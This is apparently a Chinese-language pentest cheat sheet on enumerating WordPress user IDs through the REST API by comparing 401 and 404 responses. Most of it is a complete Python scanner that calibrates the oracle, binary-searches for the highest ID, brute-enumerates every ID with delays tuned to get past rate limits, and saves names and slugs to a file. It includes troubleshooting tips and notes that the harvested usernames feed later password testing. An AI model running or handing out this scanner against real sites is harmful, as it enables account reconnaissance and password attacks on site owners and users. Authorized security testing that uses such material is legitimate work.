# WordPress REST /wp-json/wp/v2/users/<id> 401 vs 404 用户 ID 存在性枚举

## 适用场景

`/wp-json/wp/v2/users?per_page=100`（列表）被拦（401/403）或只返回部分字段，
但逐 ID 单查仍能区分「存在」与「不存在」。常见于装了安全插件/REST 加固的 WordPress。

## 判据（三种响应，务必先做单条校准）

| 响应 | body code | 含义 |
|---|---|---|
| 200 | — | ID 存在且有已发布文章 → **直接回显 name/slug，用户名白拿** |
| 401 | `rest_user_cannot_view` | ID **存在**，但当前匿名视角不可见（无文章/被隐藏） |
| 404 | `rest_user_invalid_id` | ID **不存在** |
| 401/403 且 body 无上述 code、或全站同样响应 | — | WAF/统一登录拦截，**oracle 失效** |

要点：必须同时观察到 401 和 404 两种不同 code，才能把 401 认定为存在性信号；
只看 401 一律回 401 的目标，不能当作枚举成立。

## 探测脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# WordPress REST 用户 ID 存在性枚举（401 vs 404 oracle）
# 用法: python3 wp_rest_user_id_oracle.py https://TARGET [start] [end]
import sys, json, time, urllib.request, urllib.error

BASE   = (sys.argv[1] if len(sys.argv) > 1 else "https://TARGET").rstrip("/")
START  = int(sys.argv[2]) if len(sys.argv) > 2 else 1
END    = int(sys.argv[3]) if len(sys.argv) > 3 else 20000
DELAY  = 0.3    # Cloudflare 站建议 >=0.5
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0 Safari/537.36")


def probe(i, rest_route=False):
    if rest_route:
        url = f"{BASE}/?rest_route=/wp/v2/users/{i}"
    else:
        url = f"{BASE}/wp-json/wp/v2/users/{i}"
    req = urllib.request.Request(url, headers={"User-Agent": UA,
                                              "Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(4000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)


def classify(code, body):
    if "rest_user_cannot_view" in body: return "EXISTS_HIDDEN"
    if "rest_user_invalid_id" in body:  return "ABSENT"
    if code == 200:                     return "EXISTS_PUBLIC"
    if code in (401, 403, 429):         return "BLOCKED?"
    return f"OTHER_{code}"


def get_json(body):
    try:
        return json.loads(body)
    except Exception:
        return None


def main():
    # --- 步骤 0: 校准，必须同时看到 401 与 404，否则 oracle 不成立 ---
    c1, b1 = probe(1)
    c2, b2 = probe(END)
    print(f"[calib] id=1 -> {c1} {classify(c1, b1)}")
    print(f"[calib] id={END} -> {c2} {classify(c2, b2)}")
    if classify(c2, b2) != "ABSENT":
        print("[!] 远端 ID 未返回 rest_user_invalid_id：可能 oracle 失效或 END 太小，先排查")
        return
    if classify(c1, b1) == "ABSENT":
        print("[!] id=1 不存在（站点可能从更大 ID 起），改用其他已知存在 ID 校准")

    # --- 步骤 1: 二分找最大存在 ID（首页 401/200 均视为存在） ---
    lo, hi = 1, END
    while lo < hi:
        mid = (lo + hi + 1) // 2
        c, b = probe(mid)
        k = classify(c, b)
        # ABSENT 才收缩上界；BLOCKED? 视为不确定，向小探
        if k == "ABSENT":
            hi = mid - 1
        else:
            lo = mid
        time.sleep(DELAY)
    max_id = lo
    print(f"[*] 最大存在 ID ~= {max_id}")

    # --- 步骤 2: 全量枚举，落盘 ---
    hits = []
    for i in range(START, max_id + 1):
        c, b = probe(i)
        k = classify(c, b)
        if k in ("EXISTS_HIDDEN", "EXISTS_PUBLIC"):
            rec = {"id": i, "state": k}
            if k == "EXISTS_PUBLIC":
                d = get_json(b)
                if isinstance(d, dict):
                    rec["name"] = d.get("name")
                    rec["slug"] = d.get("slug")
                    rec["link"] = d.get("link")
            hits.append(rec)
            print(f"[+] {i} {k} {rec.get('slug') or ''}")
        time.sleep(DELAY)

    with open("wp_user_ids.json", "w", encoding="utf-8") as f:
        json.dump(hits, f, ensure_ascii=False, indent=1)
    print(f"[done] 存在 {len(hits)} / 扫描 {max_id - START + 1}，结果 wp_user_ids.json")


if __name__ == "__main__":
    main()
```

## 失败/常见原因

- **只有 401，没有 404**：站点对所有路径返回统一 401（REST 全面禁用或 WAF 挑战页），oracle 不成立。
- **/wp-json 404**：改用 `/?rest_route=/wp/v2/users/<id>`；或站点用了子目录（`/blog/wp-json/...`）。
- **200 但 body 是空数组 / 只有 id**：字段被 `rest_prepare_user` 过滤，但存在性仍可判。
- **401/403 夹着 429**：被限速，降低频率、单 IP 间隔 ≥0.5s，不要并发。
- **列表接口本来就 200**：不必逐 ID 打，直接 `?per_page=100&page=N` 分页拉全量更快。
- 拿到 ID/用户名后仅用于后续授权范围内的口令测试；存在性 ≠ 可登录。
